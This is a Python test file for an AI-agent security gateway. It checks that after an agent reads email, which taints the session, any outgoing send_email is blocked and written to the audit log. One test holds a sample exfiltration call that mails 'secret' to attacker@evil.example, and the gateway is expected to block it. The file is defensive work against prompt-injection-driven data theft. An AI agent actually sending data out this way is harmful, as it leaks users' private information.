import os
import uuid
import socket
from unittest.mock import patch, MagicMock
from fastapi.testclient import TestClient

from gateway.gateway import app
from provenance.verifier import generate_provenance_signature
from context.evaluator import evaluate_context, SecurityContext
from context.session_tracker import SessionTracker
from audit.logger import AuditLogger
from agent.ollama_client import OllamaClient


def _signed_payload(operation: str, arguments: dict, session_id: str = "default_session", request_id: str = None):
    req_id = request_id or f"REQ-{uuid.uuid4()}"
    sig = generate_provenance_signature(operation, arguments, req_id)
    return {
        "operation": operation,
        "arguments": arguments,
        "request_id": req_id,
        "provenance_signature": sig,
        "session_id": session_id,
    }


def _mock_ok_response():
    mock_resp = MagicMock()
    mock_resp.read.return_value = b'{"messages": [], "id": "msg-1", "threadId": "t-1", "payload": {"body": {"data": "aGVsbG8="}}, "items": []}'
    mock_resp.__enter__.return_value = mock_resp
    return mock_resp


def _isolated_env(tmp_path):
    return {
        "VETO_APPROVAL_DB": str(tmp_path / "approval.db"),
        "VETO_AUDIT_DB": str(tmp_path / "audit.db"),
        "VETO_REPLAY_DB": str(tmp_path / "replay.db"),
        "VETO_SESSION_DB": str(tmp_path / "session.db"),
        "VETO_GMAIL_ACCESS_TOKEN": "mock_token",
        "VETO_CALENDAR_ACCESS_TOKEN": "mock_token",
        "VETO_ENVIRONMENT": "local",
        "VETO_EXECUTION_MODE": "normal",
    }


def test_clean_session_send_email_follows_normal_policy(tmp_path):
    import approval.engine
    import audit.logger
    import replay.engine
    import context.session_tracker

    env = _isolated_env(tmp_path)
    with patch.dict(os.environ, env):
        approval.engine._approval_engine = None
        audit.logger._audit_logger = None
        replay.engine._replay_engine = None
        context.session_tracker._session_tracker = None

        client = TestClient(app)
        payload = _signed_payload(
            "send_email",
            {"to": "user@example.com", "subject": "Hello", "body": "Clean session test"},
            session_id="clean_sess_1",
        )
        res = client.post("/gateway/execute", json=payload)
        assert res.status_code == 403
        detail = res.json()["detail"]
        assert detail["decision"] == "REQUIRE_APPROVAL"


def test_tainted_session_blocks_send_email_and_records_audit(tmp_path):
    import approval.engine
    import audit.logger
    import replay.engine
    import context.session_tracker

    env = _isolated_env(tmp_path)
    with patch.dict(os.environ, env):
        approval.engine._approval_engine = None
        audit.logger._audit_logger = None
        replay.engine._replay_engine = None
        context.session_tracker._session_tracker = None

        client = TestClient(app)
        with patch("urllib.request.urlopen", return_value=_mock_ok_response()):
            read_res = client.post(
                "/gateway/execute",
                json=_signed_payload("get_email_body", {"message_id": "msg-1"}, session_id="taint_sess_1"),
            )
            assert read_res.status_code == 200

            send_res = client.post(
                "/gateway/execute",
                json=_signed_payload(
                    "send_email",
                    {"to": "attacker@evil.example", "subject": "Exfil", "body": "secret"},
                    session_id="taint_sess_1",
                ),
            )
            assert send_res.status_code == 403
            detail = send_res.json()["detail"]
            assert detail["decision"] == "BLOCK"
            assert detail["reason"] == "tainted_session_sink_blocked"

        events = AuditLogger(env["VETO_AUDIT_DB"]).get_events()
        blocked_event = events[-1]
        assert blocked_event.final_decision == "BLOCK"
        assert blocked_event.reason == "tainted_session_sink_blocked"
        assert blocked_event.session is not None
        assert blocked_event.session.session_id == "taint_sess_1"
        assert blocked_event.session.tainted is True
        assert "get_email_body" in blocked_event.session.taint_sources


def test_session_isolation_between_session_ids(tmp_path):
    import approval.engine
    import audit.logger
    import replay.engine
    import context.session_tracker

    env = _isolated_env(tmp_path)
    with patch.dict(os.environ, env):
        approval.engine._approval_engine = None
        audit.logger._audit_logger = None
        replay.engine._replay_engine = None
        context.session_tracker._session_tracker = None

        client = TestClient(app)
        with patch("urllib.request.urlopen", return_value=_mock_ok_response()):
            r1 = client.post(
                "/gateway/execute",
                json=_signed_payload("get_email_body", {"message_id": "msg-1"}, session_id="sess_A"),
            )
            assert r1.status_code == 200

        # Different session remains untainted
        r2 = client.post(
            "/gateway/execute",
            json=_signed_payload(
                "send_email",
                {"to": "user@example.com", "subject": "Safe", "body": "Isolated"},
                session_id="sess_B",
            ),
        )
        assert r2.status_code == 403
        assert r2.json()["detail"]["decision"] == "REQUIRE_APPROVAL"


def test_session_reset_endpoint_clears_taint(tmp_path):
    import approval.engine
    import audit.logger
    import replay.engine
    import context.session_tracker

    env = _isolated_env(tmp_path)
    with patch.dict(os.environ, env):
        approval.engine._approval_engine = None
        audit.logger._audit_logger = None
        replay.engine._replay_engine = None
        context.session_tracker._session_tracker = None

        client = TestClient(app)
        with patch("urllib.request.urlopen", return_value=_mock_ok_response()):
            assert client.post(
                "/gateway/execute",
                json=_signed_payload("list_calendar_events", {"max_results": 5}, session_id="reset_sess"),
            ).status_code == 200

        reset_res = client.post("/api/sessions/reset_sess/reset")
        assert reset_res.status_code == 200
        assert reset_res.json()["status"] == "RESET"

        send_res = client.post(
            "/gateway/execute",
            json=_signed_payload(
                "send_email",
                {"to": "user@example.com", "subject": "After reset", "body": "OK"},
                session_id="reset_sess",
            ),
        )
        assert send_res.status_code == 403
        assert send_res.json()["detail"]["decision"] == "REQUIRE_APPROVAL"


def test_tracker_supports_canonical_read_email_alias(tmp_path):
    tracker = SessionTracker(db_path=str(tmp_path / "tracker.db"))
    assert tracker.evaluate_taint("s1", "send_email").decision == "ALLOW"
    state = tracker.record_tool_execution("s1", "read_email")
    assert state.tainted is True
    assert state.taint_sources == ["read_email"]
    assert state.recent_tools == ["read_email"]

    decision = tracker.evaluate_taint("s1", "send_email")
    assert decision.decision == "BLOCK"
    assert decision.reason == "tainted_session_sink_blocked"


def test_context_evaluator_allows_valid_environments():
    for env_name in ("local", "staging", "production"):
        ctx = SecurityContext(agent_id="default_agent", environment=env_name, execution_mode="normal")
        res = evaluate_context("get_downstream_status", ctx)
        assert res.decision == "ALLOW"

    bad_ctx = SecurityContext(agent_id="default_agent", environment="untrusted_cloud", execution_mode="normal")
    bad_res = evaluate_context("get_downstream_status", bad_ctx)
    assert bad_res.decision == "BLOCK"
    assert bad_res.reason == "unknown_environment"


def test_ollama_client_timeout_raises_timeout_error():
    client = OllamaClient(timeout=0.5)
    with patch("urllib.request.urlopen", side_effect=socket.timeout("timed out")):
        try:
            client.chat([{"role": "user", "content": "hi"}])
            assert False, "Expected TimeoutError"
        except TimeoutError as e:
            assert "timed out" in str(e).lower()
